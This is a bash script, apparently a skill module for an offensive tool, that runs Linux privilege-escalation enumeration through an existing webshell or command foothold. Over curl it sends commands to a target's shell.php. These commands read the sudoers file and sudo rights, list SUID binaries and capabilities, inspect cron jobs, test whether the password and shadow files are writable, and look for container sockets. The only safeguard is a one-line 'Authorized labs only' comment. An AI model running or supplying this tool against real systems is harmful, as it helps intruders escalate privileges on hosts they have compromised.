#!/usr/bin/env bash
# =============================================================================
# Argus Shell Skill: privesc.sh
# Linux privilege-escalation enumeration over an existing foothold (webshell/SSH).
# Runs via a provided command executor: privesc.sh <executor_url_or_cmd_prefix>
# Example: ./privesc.sh "http://target/shell.php?c="
# Checks: identity, sudo, SUID, capabilities, cron, writable auth files, docker.
# Authorized labs only.
# =============================================================================
set -uo pipefail

EXEC_PREFIX="${1:-}"
if [[ -z "$EXEC_PREFIX" ]]; then
    echo "usage: $0 <url-prefix-or-cmd-prefix>" >&2
    exit 2
fi

run() { # run a command through the foothold, print stdout
    if [[ "$EXEC_PREFIX" == http* ]]; then
        curl -sS --max-time 20 --get --data-urlencode "c=$1" "$EXEC_PREFIX" 2>/dev/null
    else
        eval "$EXEC_PREFIX '$1'" 2>/dev/null
    fi
}

say() { printf '%s\n' "$*"; }

echo "[privesc] executor=$EXEC_PREFIX"

# ---------- identity ----------
id_out="$(run 'id; uname -a; hostname; cat /etc/os-release 2>/dev/null | head -3')"
echo "privesc.identity	info	$id_out"
echo "$id_out" | grep -q 'uid=0' && echo "privesc.root	confirmed	already root"

# ---------- sudo ----------
sudo_out="$(run 'sudo -n -l 2>&1; cat /etc/sudoers 2>/dev/null | grep -vE "^#|^$" | head -20')"
if echo "$sudo_out" | grep -qi 'NOPASSWD'; then
    echo "privesc.sudo	nopasswd	$sudo_out"
fi
echo "$sudo_out" | grep -qi '/usr/bin/find\|/usr/bin/vim\|/usr/bin/nano\|/usr/bin/man\|/usr/bin/awk' && \
    echo "privesc.sudo.interesting	sudo_bins_found	$sudo_out"

# ---------- SUID / capabilities ----------
suid_out="$(run 'find / -xdev -perm -4000 -type f 2>/dev/null; echo ---CAPS---; getcap -r / 2>/dev/null | head -30')"
echo "$suid_out" | grep -iE '/(sudo|passwd|mount|find|vim|nano|less|more|awk|perl|python|bash|sh|cp|mv|tar|zip|gcc|xxd|nmap|env|pkexec)$' | \
    while IFS= read -r line; do
        echo "privesc.suid	interesting	$line"
    done
echo "$suid_out" | grep -A 30 '---CAPS---' | grep '=' | while IFS= read -r cap; do
    echo "privesc.capability	found	$cap"
done

# ---------- cron ----------
cron_out="$(run 'cat /etc/crontab 2>/dev/null; ls -la /etc/cron.d /etc/cron.daily /etc/cron.hourly 2>/dev/null; crontab -l 2>&1')"
echo "$cron_out" | grep -iE '/tmp|/var/tmp|writable|chmod|curl|wget|bash|sh \-c' | while IFS= read -r line; do
    echo "privesc.cron	suspicious	$line"
done

# ---------- writable auth files ----------
auth_out="$(run 'ls -la /etc/passwd /etc/shadow /etc/sudoers /etc/sudoers.d 2>&1; test -w /etc/passwd && echo PASSWD_WRITABLE; test -w /etc/shadow && echo SHADOW_WRITABLE')"
echo "$auth_out" | grep -E 'WRITABLE' | while IFS= read -r line; do
    echo "privesc.authfile	writable	$line"
done

# ---------- docker / container ----------
docker_out="$(run 'ls -la /var/run/docker.sock /run/docker.sock /run/podman/podman.sock 2>&1; cat /run/.containerenv 2>&1; id')"
echo "$docker_out" | grep -iE 'docker.sock|podman.sock|containerenv' | while IFS= read -r line; do
    echo "privesc.container	socket	$line"
done

# ---------- kernel ----------
kern_out="$(run 'uname -a; cat /etc/issue 2>/dev/null')"
echo "privesc.kernel	info	$kern_out"

echo "[privesc] done"
